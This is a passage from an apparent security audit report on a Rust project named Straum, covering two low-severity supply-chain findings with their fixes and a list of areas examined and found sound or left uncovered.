Fix: Add `/deploy/compose/dsn` to `.gitignore`.

### S-35: A yanked crate is in `Cargo.lock`

- Severity: Info
- Area: supply
- Status: Open
- Confidence: Confirmed (`just audit`)
- Location: Cargo.lock (pin-project-lite 0.2.18)

Problem: `cargo audit` warns that the version is yanked. No advisory.

Scenario: None known.

Fix: Run `cargo update -p pin-project-lite`.

### S-36: `just` and `uv` in CI, and apk packages in the build stage, are not pinned

- Severity: Info
- Area: supply
- Status: Open
- Confidence: Confirmed
- Location: .github/workflows/ci.yml:47, :85, :126, :158, :168, :392,
  Dockerfile:9

Problem: `taiki-e/install-action` installs the latest versions (manifest
checksums still apply).

Scenario: A bad upstream release changes CI.

Fix: Pin `just@X` and `uv@X` to the versions in `scripts/doctor.py`.

## Examined and sound

- No `unsafe` outside `straum-libpq`: `straum`, `straum-disk` and
  `straum-pg` (outside tests) use `forbid(unsafe_code)`.
- libpq FFI: `CString` with NUL is refused, each free runs once through
  RAII, null results are checked, row and field indexes stay in range.
- SQL that Straum sends: identifiers are `[a-z_][a-z0-9_]*`, and every
  name and literal goes through `escape_identifier` or `escape_literal`.
  Slots are temporary, with generated names.
- DSN: never on argv, `Conninfo` has no `Display` and a redacted
  `Debug`, parse errors are cut before the DSN text.
- Default bind is `127.0.0.1:8080`. The Host check refuses foreign
  names on loopback. No CORS headers, and asks need
  `Content-Type: application/json`.
- Request limits: 1 MiB ask body, 10 s body and 5 s head timeouts,
  300 s connection deadline, 984 main and 16 health permits.
- Answer memory: the JSON writer reserves budget as it grows and keeps
  it until hyper sends the bytes. SSE lines escape CR, LF and control
  characters. No header value comes from client input.
- Parser: operator cap 512, sqlparser recursion limit, serde_json depth
  128, duplicate keys refused through SipHash, 100,000-item IN lists
  parse in 84 ms, `closest` runs on 63-byte names only.
- Arithmetic: bucket and range math is checked or saturating at
  `i64::MIN`/`MAX`, HAVING scale is capped at 38, a zero divisor gives
  NULL.
- WAL, pgoutput and COPY decoders: every read is bounds-checked, record
  CRC is checked, pglz and lz4 check offsets and exact output size,
  numerics and timestamps use checked arithmetic.
- Save file reader: each length is checked against the file before an
  allocation, frames are capped at 4 MiB, CRC seeds bind the file,
  section and frame. Temp files use `create_new` with random names.
  Saves are atomic (fsync, rename, directory fsync).
- Supply chain: all crates from crates.io, each external crate has a
  reason, `sqlparser` pinned exactly, Docker bases pinned by digest,
  CI actions pinned by SHA with `contents: read`, no
  `pull_request_target`, release inputs pass through `env`, signed
  provenance.
- Helm: non-root, read-only root file system, `drop: ALL`, seccompProfile
  `RuntimeDefault`, no service account token, DSN from `existingSecret`.
- Python tools: no `shell=True`, `eval` or `pickle`, downloads checked
  by SHA-256. No committed secrets found.

## Not covered

- No fuzzing, and no test against a live malicious PostgreSQL server.
- Spec walker (`sql/view.rs`) in depth: spec text comes from the
  operator only.
- GitHub repository settings (branch protection, private vulnerability
  reports) and the published image and chart on GHCR.
- S-03, S-06, S-07 and S-14 are traced, not reproduced.
